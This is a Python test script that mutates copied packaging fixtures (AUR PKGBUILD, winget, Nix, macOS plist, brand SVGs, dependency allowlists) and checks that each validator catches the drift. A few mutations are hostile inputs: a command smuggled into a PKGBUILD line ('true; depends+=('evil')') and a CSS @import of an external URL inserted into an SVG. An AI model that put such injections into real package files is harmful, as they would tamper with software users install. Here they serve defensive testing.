#!/usr/bin/env python3
"""Functional packaging tests: temp-prefix install/uninstall.

Runs the real installer scripts against stub binaries (the
scripts only copy files; compiling 38 release binaries to test
copying would prove nothing extra) and asserts what lands
where:

- check-release-facts.py secondary counts (ARCHITECTURE +
  draft-notes re-measure + every stacked gallery header) pass
  on a matching fixture and fail on mutated counts;
- check-suite-catalog.py passes, and fails on a mutated fixture
  (catalog row removed, stale exe added to the .iss, dropped
  OpenWithProgids association, seized default handler) so the
  drift guard itself is tested, not just trusted;
- packaging/test-checker-mutations.py runs here: every seeded
  false-green mutation (android/examples/deps/workspace/brand/
  icons + winget/nix/macos/shell-integration/suite-catalog/
  release-facts) must be caught by its checker on a fixture
  tree, with a pinned mutation-count floor so an emptied
  harness cannot exit 0;
- app_manifest.py check + check-generated pass (19 manifests,
  generated pair per app byte-diffed, suite-catalog/entry-point
  claims audit), and the drift gate fails on stale/missing/
  extra/symlinked generated fixtures and catalog mutations;
  the seeded test_app_manifest.py suite runs here and in
  packaging.yml with a pinned test-count floor (an emptied or
  all-skipped suite exits 0 under unittest, so rc0 alone would
  be false-green), and every packaging.yml checker step is
  pinned as an exact uncommented run: command, not a substring;
- assets/check-icons.py passes, and fails on a fixture with a
  wrong-size ladder PNG and a missing suite SVG;
- packaging/distro/validate-distro.sh passes;
- packaging/aur/check-aur.py passes, and fails on a desynced
  .SRCINFO fixture (static PKGBUILD check only -- makepkg/namcap
  still owed on real Arch, issue #7);
- packaging/nix/check-nix.py passes, and fails on a version-
  desynced package.nix fixture (static check only -- nix build
  still owed on a real Nix host);
- packaging/macos/check-macos.py passes, and fails when the
  core Info.plist version is hardcoded instead of the
  __VERSION__ token (static check only -- Gatekeeper/real-Mac
  smoke still owed);
- android/check-android.py passes, and fails on a fixture whose
  Protocol.kt frame kind drifts from crates/core/src/nearby.rs
  (static lockstep only -- Gradle/device build still owed);
- the Store listing validator's unit tests pass, and its live
  failure set is exactly the 4 known undersized-screenshot
  items (recapture at >=1366x768 still owed; a new problem, or
  a recapture fixing one, must update the pin deliberately --
  the listing is not submittable and nothing is submitted);
- packaging/check-workspace.py passes, and fails on fixtures
  with a desynced crate version and an unaccounted crates/
  directory (static metadata pin only -- cargo build remains
  the compile authority);
- brand/check-brand.py passes, and fails on a fixture whose
  social-preview PNG is the wrong size for its filename/README
  claim (asset honesty only -- uploads stay manual);
- packaging/check-dependencies.py passes, and fails on a fixture
  whose ci.yml allowlist drops a shipped crate (local ADR 0002
  parity -- advisory status stays with CI cargo audit);
- every repo path referenced by a workflow file (run scripts,
  path filters) exists / glob-matches, so a rename cannot
  silently break a CI trigger or step;
- every third-party workflow action is allowlisted at one
  pinned ref (no floating branch, no version skew between
  workflows, no unreviewed new action);
- Linux install.sh --suite=all into a temp CRABBY_PREFIX:
  every catalog binary + .desktop, shell surfaces and the
  headless agent tools NoDisplay,
  MimeType/ExecArgs/GenericName from the catalog, manifest,
  icons, context menus; selective uninstall removes only the
  selection; full uninstall removes everything it installed
  and leaves user files/settings alone; a missing binary
  fails preflight and installs nothing;
- macOS make-app.sh --suite=all: one .app per catalog row with
  matching Info.plist binary/display/bundle id and exec bit;
  a missing binary fails preflight and writes no bundles;
- portable zips (fixture tree, stub binaries): macOS
  package-zip.sh core + --apps staging, exec bits and SHA-256
  line in the zip, unknown option/arch refusals; Windows
  package-zip.sh SKIP_BUILD staging (exe + crabby_shell.dll
  side by side, docs, version from Cargo.toml / VERSION
  override, missing DLL refuses), and package-zip.ps1 pinned
  to the same staged set (no PowerShell here to run it).

What this cannot prove (no ISCC/Windows/macOS here): the ISCC
compile and silent install/uninstall themselves run in the
Windows CI job (packaging.yml windows-installer, stub binaries;
full build on workflow_dispatch). This file asserts that job
and its script stay wired, and that the workflow path filter
covers every file an installer reads or ships. Gatekeeper and
real-hardware Windows smoke remain manual (installer-notes.md).

Stdlib only. Exit 1 on the first failed assertion batch.
"""
import glob as globmod
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile

ROOT = pathlib.Path(__file__).resolve().parent.parent
FAILURES = []


def check(cond, msg):
    print(("ok   " if cond else "FAIL ") + msg)
    if not cond:
        FAILURES.append(msg)


def run(cmd, env=None, cwd=ROOT, timeout=None):
    # Fixture binaries are stubs; packaging scripts refuse stubs
    # by default (arch/magic gating), so tests opt in explicitly.
    # A caller-passed env wins (refusal tests pass =0).
    merged = dict(os.environ, CRABBY_ALLOW_STUB_BINARIES="1")
    if env is not None:
        merged.update(env)
    return subprocess.run(cmd, cwd=cwd, env=merged, text=True,
                          capture_output=True, timeout=timeout)


def catalog():
    rows = []
    for line in (ROOT / "packaging/suite-apps.tsv").read_text().splitlines():
        if line and not line.startswith("#") and not line.startswith("id\t"):
            rows.append(line.split("\t"))
    return rows


def stub_binaries(directory, rows):
    directory.mkdir(parents=True, exist_ok=True)
    for row in rows:
        stub = directory / row[1]
        stub.write_text("#!/bin/sh\nexit 0\n")
        stub.chmod(0o755)


def test_checker(rows, tmp):
    proc = run([sys.executable, "packaging/check-suite-catalog.py"])
    check(proc.returncode == 0 and "40 rows" in proc.stdout,
          f"catalog checker passes ({proc.stdout.strip()})")
    proc = run([sys.executable, "packaging/aur/check-aur.py"])
    check(proc.returncode == 0,
          f"AUR static check passes ({proc.stdout.strip()})")
    aur = tmp / "aur-fixture"
    shutil.copytree(ROOT / "packaging/aur", aur / "packaging/aur")
    (aur / "packaging/linux").mkdir(parents=True)
    shutil.copy(ROOT / "packaging/linux/crabbyfiles.desktop",
                aur / "packaging/linux/crabbyfiles.desktop")
    (aur / "crates/app").mkdir(parents=True)
    shutil.copy(ROOT / "crates/app/Cargo.toml", aur / "crates/app/Cargo.toml")
    shutil.copy(ROOT / "LICENSE", aur / "LICENSE")
    shutil.copytree(ROOT / "assets", aur / "assets",
                    ignore=shutil.ignore_patterns("suite", "*.ico"))
    def aur_on_fixture():
        return run([sys.executable, str(ROOT / "packaging/aur/check-aur.py"),
                    "--root", str(aur)])
    check(aur_on_fixture().returncode == 0,
          "AUR check passes on unmutated fixture")
    srcinfo = aur / "packaging/aur/.SRCINFO"
    srcinfo.write_text(srcinfo.read_text().replace(
        "pkgver = 0.2.0", "pkgver = 0.1.0"))
    proc = aur_on_fixture()
    check(proc.returncode == 1 and "desync" in proc.stdout,
          "AUR check fails on desynced .SRCINFO (drift guard)")
    srcinfo.write_text(srcinfo.read_text().replace(
        "pkgver = 0.1.0", "pkgver = 0.2.0"))
    pkgbuild = aur / "packaging/aur/PKGBUILD"
    pkgbuild.write_text(pkgbuild.read_text() + "\npkgver=9.9.9\n")
    proc = aur_on_fixture()
    check(proc.returncode == 1 and "assigned more than once" in proc.stdout,
          "AUR check fails on duplicate pkgver assignment "
          "(bash last-wins, parser first-match)")
    pkgbuild_original = pkgbuild.read_text().replace(
        "\npkgver=9.9.9\n", "\n")
    for label, mutation in (
            ("element assignment", "sha256sums[0]='deadbeef'\n"),
            ("separator mutation", "true; depends+=('evil')\n")):
        pkgbuild.write_text(pkgbuild_original + mutation)
        proc = aur_on_fixture()
        check(proc.returncode == 1 and "mutated" in proc.stdout,
              f"AUR check fails on {label}")
    pkgbuild.write_text(pkgbuild_original)
    srcinfo.write_text(srcinfo.read_text().replace(
        "pkgbase = crabbyfiles", "pkgbase = other"))
    proc = aur_on_fixture()
    check(proc.returncode == 1 and "pkgbase desync" in proc.stdout,
          "AUR check fails on pkgbase desync")
    srcinfo.write_text(srcinfo.read_text().replace(
        "pkgbase = other", "pkgbase = crabbyfiles"))
    for script in ("packaging/aur/check-aur.py",
                   "packaging/check-suite-catalog.py"):
        for bad in (["--root", ".", "--root", "."],
                    ["--root=.", "--root=."],
                    ["--ro", "."]):
            proc = run([sys.executable, script, *bad])
            check(proc.returncode == 2 and "Traceback" not in proc.stderr,
                  f"{script} refuses {bad} rc2")
        proc = run([sys.executable, script, "--root", str(tmp / "nope")])
        check(proc.returncode == 1 and "Traceback" not in proc.stderr,
              f"{script} missing --root tree is clean rc1")
    # Abbreviated long flags must not bypass strict-arg checks
    # (argparse allow_abbrev=False everywhere): --ro is not --root.
    for script in ("packaging/macos/check-macos.py",
                   "packaging/nix/check-nix.py",
                   "packaging/windows/validate-iss.py",
                   "packaging/windows/winget/check-winget.py",
                   "examples/check-examples.py",
                   "android/check-android.py"):
        proc = run([sys.executable, script, "--ro", "."])
        check(proc.returncode == 2 and "Traceback" not in proc.stderr,
              f"{script} refuses abbreviated --ro rc2")
    proc = run([sys.executable, "packaging/windows/validate-iss.py",
                "--is", "x.iss"])
    check(proc.returncode == 2 and "Traceback" not in proc.stderr,
          "validate-iss.py refuses abbreviated --is rc2")
    proc = run([sys.executable, "packaging/distro/qemu-serial-driver.py",
                "--log", str(tmp / "serial.log"), "--timeou", "5",
                "--expect", "y", "--", "true"])
    check(proc.returncode == 2 and "Traceback" not in proc.stderr,
          "qemu-serial-driver.py refuses abbreviated --timeou rc2")
    proc = run([sys.executable, "packaging/check-workspace.py"])
    check(proc.returncode == 0,
          f"workspace metadata pin passes ({proc.stdout.strip()})")
    ws = tmp / "workspace-fixture"
    ws.mkdir(parents=True)
    shutil.copy(ROOT / "Cargo.toml", ws / "Cargo.toml")
    for manifest in ROOT.glob("crates/*/Cargo.toml"):
        dest = ws / "crates" / manifest.parent.name
        dest.mkdir(parents=True, exist_ok=True)
        shutil.copy(manifest, dest / "Cargo.toml")
    (ws / "research/kernel").mkdir(parents=True)

    def workspace_on_fixture():
        return run([sys.executable,
                    str(ROOT / "packaging/check-workspace.py"),
                    "--root", str(ws)])

    check(workspace_on_fixture().returncode == 0,
          "workspace pin passes on unmutated fixture")
    core_manifest = ws / "crates/core/Cargo.toml"
    core_manifest.write_text(core_manifest.read_text().replace(
        'version = "0.2.0"', 'version = "0.2.1"', 1))
    proc = workspace_on_fixture()
    check(proc.returncode == 1 and "crates/core" in proc.stdout,
          "workspace pin fails on desynced crate version "
          "(drift guard)")
    core_manifest.write_text(core_manifest.read_text().replace(
        'version = "0.2.1"', 'version = "0.2.0"', 1))
    (ws / "crates/crabby-orphan").mkdir()
    proc = workspace_on_fixture()
    check(proc.returncode == 1 and "crabby-orphan" in proc.stdout,
          "workspace pin fails on unaccounted crates/ directory "
          "(drift guard)")
    (ws / "crates/crabby-orphan").rmdir()
    ws_toml = ws / "Cargo.toml"
    ws_original = ws_toml.read_text()
    for bad in ('[workspace]\nmembers = "crates/app"\n',
                '[workspace]\nmembers = [123]\n',
                'workspace = 123\n'):
        ws_toml.write_text(bad)
        proc = workspace_on_fixture()
        check(proc.returncode == 1
              and "Traceback" not in proc.stderr,
              "workspace pin lists TOML type confusion cleanly "
              f"(rc={proc.returncode})")
    ws_toml.unlink()
    os.mkfifo(ws_toml)
    try:
        proc = subprocess.run(
            [sys.executable,
             str(ROOT / "packaging/check-workspace.py"),
             "--root", str(ws)],
            capture_output=True, text=True, timeout=10)
        check(proc.returncode == 1
              and "Traceback" not in proc.stderr,
              "workspace pin refuses fifo Cargo.toml without "
              "hanging")
    except subprocess.TimeoutExpired:
        check(False, "workspace pin refuses fifo Cargo.toml "
                     "without hanging")
    ws_toml.unlink()
    ws_toml.write_text(ws_original)
    proc = run([sys.executable, "packaging/windows/winget/check-winget.py"])
    check(proc.returncode == 0,
          f"winget static check passes ({proc.stdout.strip()})")
    winget = tmp / "winget-fixture"
    shutil.copytree(ROOT / "packaging/windows/winget",
                    winget / "packaging/windows/winget")
    (winget / "crates/app").mkdir(parents=True)
    shutil.copy(ROOT / "crates/app/Cargo.toml",
                winget / "crates/app/Cargo.toml")
    shutil.copy(ROOT / "packaging/suite-apps.tsv",
                winget / "packaging/suite-apps.tsv")
    def winget_on_fixture():
        return run([sys.executable,
                    str(ROOT / "packaging/windows/winget/check-winget.py"),
                    "--root", str(winget)])
    check(winget_on_fixture().returncode == 0,
          "winget check passes on unmutated fixture")
    draft = next((winget / "packaging/windows/winget").glob(
        "draft-*/*.installer.yaml"))
    draft_original = draft.read_text()
    draft.write_text(draft_original.replace(
        "REPLACE_WITH_SHA256_OF_PUBLISHED_SETUP_EXE", "abc123"))
    proc = winget_on_fixture()
    check(proc.returncode == 1 and "placeholder" in proc.stdout,
          "winget check fails on fake draft hash (drift guard)")
    # A commented placeholder in front of a real URL/hash, a
    # second arm64 installer entry, and a quoted duplicate key
    # all used to pass: only the first unanchored URL/hash and
    # first Architecture were ever checked.
    draft.write_text(draft_original.replace(
        "Installers:",
        "# InstallerUrl: REPLACE_WITH_X\n"
        "# InstallerSha256: REPLACE_WITH_Y\nInstallers:").replace(
        "InstallerUrl: REPLACE_WITH_PUBLISHED_HTTPS_URL_OF_"
        "crabbyfiles-0.2.0-setup.exe",
        "InstallerUrl: https://example.invalid/setup.exe"))
    proc = winget_on_fixture()
    check(proc.returncode == 1 and "placeholder" in proc.stdout,
          "winget check fails when a comment placeholder fronts "
          "a real InstallerUrl")
    draft.write_text(draft_original.replace(
        "ManifestType: installer",
        "- Architecture: arm64\n"
        "  InstallerUrl: https://example.invalid/arm.exe\n"
        "  InstallerSha256: " + "b" * 64 + "\n"
        "ManifestType: installer"))
    proc = winget_on_fixture()
    check(proc.returncode == 1 and "Architecture" in proc.stdout,
          "winget check fails on a second arm64 installer entry")
    draft.write_text(draft_original + '"PackageVersion": 9.9.9\n')
    proc = winget_on_fixture()
    check(proc.returncode == 1 and "duplicate YAML key" in proc.stdout,
          "winget check fails on quoted duplicate PackageVersion")
    draft.write_text(draft_original.replace(
        "InstallModes:\n- interactive\n- silent\n"
        "- silentWithProgress",
        "InstallModes: [interactive] # silent silentWithProgress"))
    proc = winget_on_fixture()
    check(proc.returncode == 1 and "InstallModes" in proc.stdout,
          "winget check fails when a comment names the "
          "missing InstallModes")
    draft.write_text(draft_original.replace(
        "ManifestType: installer",
        "InstallerSwitches:\n  Custom: /TASKS=fileassoc\n"
        "ManifestType: installer"))
    proc = winget_on_fixture()
    check(proc.returncode == 1 and "fileassoc" in proc.stdout,
          "winget check fails on forced fileassoc task")
    draft.write_text(draft_original)
    proc = run([sys.executable, "packaging/nix/check-nix.py"])
    check(proc.returncode == 0,
          f"Nix static check passes ({proc.stdout.strip()})")
    nix = tmp / "nix-fixture"
    shutil.copytree(ROOT / "packaging/nix", nix / "packaging/nix")
    (nix / "packaging/linux").mkdir(parents=True)
    shutil.copy(ROOT / "packaging/linux/crabbyfiles.desktop",
                nix / "packaging/linux/crabbyfiles.desktop")
    (nix / "crates/app").mkdir(parents=True)
    shutil.copy(ROOT / "crates/app/Cargo.toml", nix / "crates/app/Cargo.toml")
    for name in ("LICENSE", "Cargo.lock", "flake.nix"):
        shutil.copy(ROOT / name, nix / name)
    shutil.copytree(ROOT / "assets", nix / "assets",
                    ignore=shutil.ignore_patterns("suite", "*.ico"))
    def nix_on_fixture():
        return run([sys.executable, str(ROOT / "packaging/nix/check-nix.py"),
                    "--root", str(nix)])
    check(nix_on_fixture().returncode == 0,
          "Nix check passes on unmutated fixture")
    pkg_nix = nix / "packaging/nix/package.nix"
    pkg_nix.write_text(pkg_nix.read_text().replace(
        'version = "0.2.0";', 'version = "0.1.0";'))
    proc = nix_on_fixture()
    check(proc.returncode == 1 and "desync" in proc.stdout,
          "Nix check fails on desynced version (drift guard)")
    proc = run([sys.executable, "packaging/macos/check-macos.py"])
    check(proc.returncode == 0,
          f"macOS static check passes ({proc.stdout.strip()})")
    mac = tmp / "macos-fixture"
    shutil.copytree(ROOT / "packaging/macos", mac / "packaging/macos")
    (mac / "crates/app").mkdir(parents=True)
    shutil.copy(ROOT / "crates/app/Cargo.toml",
                mac / "crates/app/Cargo.toml")
    def macos_on_fixture():
        return run([sys.executable,
                    str(ROOT / "packaging/macos/check-macos.py"),
                    "--root", str(mac)])
    check(macos_on_fixture().returncode == 0,
          "macOS check passes on unmutated fixture")
    plist = mac / "packaging/macos/Info.plist"
    plist.write_text(plist.read_text().replace(
        "__VERSION__", "0.1.0"))
    proc = macos_on_fixture()
    check(proc.returncode == 1 and "__VERSION__" in proc.stdout,
          "macOS check fails on hardcoded plist version (drift guard)")
    plist.write_bytes(b"not a plist")
    proc = macos_on_fixture()
    check(proc.returncode == 1 and "does not parse" in proc.stdout
          and "Traceback" not in proc.stderr,
          "macOS check lists malformed Info.plist cleanly")
    plist.unlink()
    os.mkfifo(plist)
    try:
        proc = subprocess.run(
            [sys.executable,
             str(ROOT / "packaging/macos/check-macos.py"),
             "--root", str(mac)],
            capture_output=True, text=True, timeout=10)
        check(proc.returncode == 1
              and "Traceback" not in proc.stderr,
              "macOS check refuses fifo Info.plist without hanging")
    except subprocess.TimeoutExpired:
        check(False, "macOS check refuses fifo Info.plist "
                     "without hanging")
    proc = run([sys.executable,
                "packaging/linux/check-shell-integration.py"])
    check(proc.returncode == 0,
          f"shell-integration pin passes ({proc.stdout.strip()})")
    shell_fixture = tmp / "shell-fixture"
    shutil.copytree(ROOT / "packaging/linux",
                    shell_fixture / "packaging/linux")
    (shell_fixture / "crates/platform/src").mkdir(parents=True)
    shutil.copy(ROOT / "crates/platform/src/shell.rs",
                shell_fixture / "crates/platform/src/shell.rs")
    def shell_on_fixture():
        return run([sys.executable,
                    str(ROOT / "packaging/linux/check-shell-integration.py"),
                    "--root", str(shell_fixture)])
    check(shell_on_fixture().returncode == 0,
          "shell-integration pin passes on unmutated fixture")
    nemo = shell_fixture / "packaging/linux/shell/crabbyfiles.nemo_action"
    nemo.write_text(nemo.read_text().replace("--select", "--open"))
    proc = shell_on_fixture()
    check(proc.returncode == 1 and "drifted" in proc.stdout,
          "shell-integration pin fails on drifted Nemo action")
    proc = run([sys.executable, "android/check-android.py"])
    check(proc.returncode == 0,
          f"android lockstep check passes ({proc.stdout.strip()})")
    android_fixture = tmp / "android-fixture"
    shutil.copytree(ROOT / "android", android_fixture / "android")
    (android_fixture / "crates/core/src").mkdir(parents=True)
    shutil.copy(ROOT / "crates/core/src/nearby.rs",
                android_fixture / "crates/core/src/nearby.rs")
    (android_fixture / "crates/crabby-nearby-jni/src").mkdir(parents=True)
    for name in ["Cargo.toml", "src/lib.rs"]:
        shutil.copy(ROOT / "crates/crabby-nearby-jni" / name,
                    android_fixture / "crates/crabby-nearby-jni" / name)
    def android_on_fixture():
        return run([sys.executable,
                    str(ROOT / "android/check-android.py"),
                    "--root", str(android_fixture)])
    check(android_on_fixture().returncode == 0,
          "android lockstep check passes on unmutated fixture")
    protocol = (android_fixture / "android/app/src/main/java"
                / "com/crabbyfiles/app/Protocol.kt")
    protocol.write_text(protocol.read_text().replace(
        "const val FRAME_ACK: Byte = 6",
        "const val FRAME_ACK: Byte = 7"))
    proc = android_on_fixture()
    check(proc.returncode == 1 and "FRAME_ACK" in proc.stdout,
          "android lockstep check fails on drifted FRAME_ACK")
    proc = run([sys.executable,
                "packaging/windows/store-listing/"
                "test_validate_store_listing.py"])
    check(proc.returncode == 0,
          "store listing validator unit tests pass")
    proc = run([sys.executable,
                "packaging/windows/store-listing/"
                "validate-store-listing.py"])
    fails = sorted(line.strip()[len("FAIL: "):]
                   for line in proc.stdout.splitlines()
                   if line.strip().startswith("FAIL: "))
    known = sorted(
        f"screenshot {path!r} is {size}; Store desktop "
        "screenshots must be 1366x768..3840x2160 (recapture "
        "at a larger window size)"
        for path, size in [
            ("screenshots/file-explorer/views-themes/light.png",
             "1180x760"),
            ("screenshots/file-explorer/explorer-depth/"
             "batch-rename-dark.png", "1280x820"),
            ("screenshots/file-explorer/archive/archive.png",
             "1280x900"),
            ("screenshots/file-explorer/views-themes/"
             "grid-thumbnails-glass.png", "1180x760")])
    check(proc.returncode == 1 and fails == known,
          "store listing live failures are exactly the 4 known "
          f"undersized screenshots (got {fails})")
    for argv, label in [
            (["packaging/windows/msix/test-msix.py", "--bogus"],
             "test-msix.py refuses unknown args"),
            (["packaging/linux/check-shell-integration.py",
              "--bogus"],
             "check-shell-integration.py refuses unknown args"),
            (["packaging/linux/check-shell-integration.py",
              "--root"],
             "check-shell-integration.py refuses bare --root"),
            (["packaging/linux/check-shell-integration.py",
              "--root", str(ROOT), "--root", str(ROOT)],
             "check-shell-integration.py refuses repeated --root"),
            (["packaging/windows/store-listing/"
              "validate-store-listing.py", "--bogus"],
             "validate-store-listing.py refuses flag-shaped path"),
            (["packaging/windows/store-listing/"
              "validate-store-listing.py", "a.json", "b.json"],
             "validate-store-listing.py refuses extra args")]:
        proc = run([sys.executable] + argv)
        check(proc.returncode == 2
              and "Traceback" not in proc.stderr,
              f"{label} (rc={proc.returncode})")
    proc = run([sys.executable,
                "packaging/windows/store-listing/"
                "validate-store-listing.py",
                str(tmp / "no-such-listing.json")])
    check(proc.returncode == 1
          and "Traceback" not in proc.stderr,
          "validate-store-listing.py missing file is a clean "
          f"rc1 (rc={proc.returncode})")
    proc = run([sys.executable, "examples/check-examples.py"])
    check(proc.returncode == 0,
          f"example plugin lockstep check passes ({proc.stdout.strip()})")
    examples_fixture = tmp / "examples-fixture"
    shutil.copytree(ROOT / "examples", examples_fixture / "examples")
    (examples_fixture / "crates/ui/src").mkdir(parents=True)
    for name in ["plugin.rs", "plugin_wasm.rs"]:
        shutil.copy(ROOT / "crates/ui/src" / name,
                    examples_fixture / "crates/ui/src" / name)
    (examples_fixture / "docs").mkdir()
    shutil.copy(ROOT / "docs/PLUGINS.md", examples_fixture / "docs/PLUGINS.md")
    def examples_on_fixture():
        return run([sys.executable,
                    str(ROOT / "examples/check-examples.py"),
                    "--root", str(examples_fixture)])
    check(examples_on_fixture().returncode == 0,
          "example plugin lockstep check passes on unmutated fixture")
    toml = examples_fixture / "examples/hello-plugin/plugin.toml"
    toml.write_text(toml.read_text().replace(
        'requires = ["fs.read", "ui.notify"]',
        'requires = ["fs.write", "ui.notify"]'))
    proc = examples_on_fixture()
    check(proc.returncode == 1 and "not requested" in proc.stdout + proc.stderr,
          "example plugin lockstep check fails on unrequested capability")
    proc = run([sys.executable, "assets/check-icons.py"])
    check(proc.returncode == 0,
          f"icon asset check passes ({proc.stdout.strip()})")
    icons_fixture = tmp / "icons-fixture"
    shutil.copytree(ROOT / "assets", icons_fixture / "assets")
    (icons_fixture / "crates/crabby-suite-ui/src").mkdir(parents=True)
    shutil.copy(ROOT / "crates/crabby-suite-ui/src/icons.rs",
                icons_fixture / "crates/crabby-suite-ui/src/icons.rs")
    def icons_on_fixture():
        return run([sys.executable,
                    str(ROOT / "assets/check-icons.py"),
                    "--root", str(icons_fixture)])
    check(icons_on_fixture().returncode == 0,
          "icon asset check passes on unmutated fixture")
    # Wrong-size re-export + a dropped suite SVG must both fail.
    shutil.copy(icons_fixture / "assets/icons/crabbyfiles-16.png",
                icons_fixture / "assets/icons/crabbyfiles-256.png")
    (icons_fixture / "assets/icons/suite/crabby-files.svg").unlink()
    proc = icons_on_fixture()
    check(proc.returncode == 1
          and "crabbyfiles-256.png" in proc.stdout
          and "crabby-files.svg" in proc.stdout,
          "icon asset check fails on wrong-size PNG + missing suite SVG")
    proc = run([sys.executable, "brand/check-brand.py"])
    check(proc.returncode == 0,
          f"brand asset check passes ({proc.stdout.strip()})")
    brand_fixture = tmp / "brand-fixture"
    shutil.copytree(ROOT / "brand", brand_fixture / "brand")
    def brand_on_fixture():
        return run([sys.executable,
                    str(ROOT / "brand/check-brand.py"),
                    "--root", str(brand_fixture)])
    check(brand_on_fixture().returncode == 0,
          "brand asset check passes on unmutated fixture")
    # Wrong-size re-export: avatar bytes under the social-preview
    # name must fail both the filename and README size claims.
    shutil.copy(brand_fixture / "brand/social/avatar-800.png",
                brand_fixture
                / "brand/social/github-social-preview-1280x640.png")
    proc = brand_on_fixture()
    check(proc.returncode == 1
          and "github-social-preview-1280x640" in proc.stdout,
          "brand asset check fails on wrong-size social preview")
    # Restore, then a non-numeric viewBox and a CSS external ref
    # must be listed problems (exit 1), not a traceback / silent pass.
    shutil.copy(ROOT / "brand/social/github-social-preview-1280x640.png",
                brand_fixture
                / "brand/social/github-social-preview-1280x640.png")
    lockup = brand_fixture / "brand/logo/crabbyfiles-lockup-dark.svg"
    orig = lockup.read_text()
    lockup.write_text(orig.replace('viewBox="', 'viewBox="wide ', 1)
                      .replace("</svg>",
                               "<style>@import 'https://example.invalid/x.css';"
                               "</style></svg>"))
    proc = brand_on_fixture()
    check(proc.returncode == 1
          and "is not four numbers" in proc.stdout
          and "external reference" in proc.stdout
          and "Traceback" not in proc.stdout + proc.stderr,
          "brand asset check lists bad viewBox + CSS external ref")
    lockup.write_text(orig)
    check(brand_on_fixture().returncode == 0,
          "brand asset check passes again after fixture restore")
    proc = run([sys.executable, "packaging/check-dependencies.py"])
    check(proc.returncode == 0,
          f"dependency allowlist parity passes ({proc.stdout.strip()})")
    dep_fixture = tmp / "dep-fixture"
    for rel in ("Cargo.lock", "crates/tls-rustls/Cargo.lock",
                ".github/workflows/ci.yml", "docs/DEPENDENCY_AUDIT.md"):
        dest = dep_fixture / rel
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy(ROOT / rel, dest)
    def dep_on_fixture():
        return run([sys.executable,
                    str(ROOT / "packaging/check-dependencies.py"),
                    "--root", str(dep_fixture)])
    check(dep_on_fixture().returncode == 0,
          "dependency parity passes on unmutated fixture")
    ci_yml = dep_fixture / ".github/workflows/ci.yml"
    ci_yml.write_text(ci_yml.read_text().replace(
        '              ("aead", "0.6.1"),\n', "", 1))
    proc = dep_on_fixture()
    check(proc.returncode == 1 and "aead" in proc.stdout
          and "not in ci.yml allowlist" in proc.stdout,
          "dependency parity fails on dropped allowlist entry (drift guard)")
    dep_lock = dep_fixture / "Cargo.lock"
    dep_lock.write_text(
        'version = 4\n'
        '[[package]]\nname = "a"\nversion = "1"\n'
        'source = "registry"\n'
        '[[package]]\nname = "a"\nversion = "1"\n'
        'source = "registry"\n')
    proc = dep_on_fixture()
    check(proc.returncode == 1 and "duplicate" in proc.stdout
          and "Traceback" not in proc.stderr,
          "dependency parity fails on duplicate lockfile entries")
    dep_lock.write_text('package = 123\n')
    proc = dep_on_fixture()
    check(proc.returncode == 1 and "Traceback" not in proc.stderr,
          "dependency parity lists lockfile type confusion cleanly")
    # A commented-out allowlist entry is not in the CI python
    # set, however exactly it is spelled: counting it would
    # report parity while CI rejects the crate. Junk tokens
    # inside the block and a duplicated audit headline (a
    # correct example masking a wrong real headline) likewise.
    for rel in ("Cargo.lock", "crates/tls-rustls/Cargo.lock",
                ".github/workflows/ci.yml", "docs/DEPENDENCY_AUDIT.md"):
        dest = dep_fixture / rel
        shutil.copy(ROOT / rel, dest)
    ci_yml.write_text(ci_yml.read_text().replace(
        '              ("aead", "0.6.1"),\n',
        '              # ("aead", "0.6.1"),\n', 1))
    proc = dep_on_fixture()
    check(proc.returncode == 1 and "aead" in proc.stdout,
          "dependency parity fails on commented-out allowlist entry")
    shutil.copy(ROOT / ".github/workflows/ci.yml", ci_yml)
    ci_yml.write_text(ci_yml.read_text().replace(
        '              ("aead", "0.6.1"),\n',
        '              ("aead", "0.6.1"), GARBAGE\n', 1))
    proc = dep_on_fixture()
    check(proc.returncode == 1 and "malformed" in proc.stdout
          and "Traceback" not in proc.stderr,
          "dependency parity fails on junk token in allow block")
    shutil.copy(ROOT / ".github/workflows/ci.yml", ci_yml)
    audit_doc = dep_fixture / "docs/DEPENDENCY_AUDIT.md"
    audit_lines = audit_doc.read_text().splitlines()
    headline_at = next(
        i for i, line in enumerate(audit_lines)
        if "external crates** in `Cargo.lock`" in line)
    # The headline wraps two lines; append it whole so the
    # duplicate really is a second headline match.
    audit_doc.write_text(audit_doc.read_text() + "\n"
                         + audit_lines[headline_at] + " "
                         + audit_lines[headline_at + 1].strip() + "\n")
    proc = dep_on_fixture()
    check(proc.returncode == 1 and "headline" in proc.stdout,
          "dependency parity fails on duplicated audit headline")
    proc = run(["sh", "packaging/distro/validate-distro.sh"])
    check(proc.returncode == 0, "validate-distro.sh passes" + ("" if proc.returncode == 0 else f"\n{proc.stdout}\n{proc.stderr}"))
    # Distro validator reads are bounded regular-file reads: a fifo
    # in the checked tree must refuse, never hang the validator.
    validate_src = (ROOT / "packaging/distro/validate-distro.sh").read_text()
    check(".read_text()" not in validate_src
          and ".read_bytes()" not in validate_src
          and "open(sys" not in validate_src
          and validate_src.count("O_NONBLOCK") >= 6,
          "validate-distro embedded reads stay bounded (no plain "
          "read_text/read_bytes/open)")
    drift_src = (ROOT / "packaging/distro/check-doc-drift.py").read_text()
    check("O_NONBLOCK" in drift_src and "S_ISREG" in drift_src,
          "check-doc-drift reads stay non-blocking regular-file")
    # Shell-level grep/awk/cp reads in validate-distro are covered
    # by the checked-tree preflight: a fifo package list must
    # refuse fail-closed, never hang the validator.
    check("checked-tree preflight" in validate_src
          and "refusing non-regular checked-tree file" in validate_src,
          "validate-distro checked-tree preflight present")
    preflight_fixture = tmp / "preflight-fixture"
    shutil.copytree(ROOT / "packaging/distro",
                    preflight_fixture / "packaging/distro")
    shutil.copy(ROOT / "packaging/suite-apps.tsv",
                preflight_fixture / "packaging/suite-apps.tsv")
    fifo_pkglist = (preflight_fixture / "packaging/distro/live-build"
                    / "config/package-lists/crabby.list.chroot")
    fifo_pkglist.unlink()
    os.mkfifo(fifo_pkglist)
    proc = subprocess.run(["sh", "packaging/distro/validate-distro.sh"],
                          cwd=preflight_fixture, text=True,
                          capture_output=True, timeout=30)
    check(proc.returncode == 1
          and "refusing non-regular checked-tree file" in proc.stderr,
          "validate-distro refuses fifo package list without hanging"
          + ("" if proc.returncode == 1 else
             f"\n{proc.stdout}\n{proc.stderr}"))

    # Negative fixture: only what the checker reads.
    fixture = tmp / "fixture"
    shutil.copytree(ROOT / "packaging", fixture / "packaging")
    for manifest in ROOT.glob("crates/*/Cargo.toml"):
        dest = fixture / "crates" / manifest.parent.name
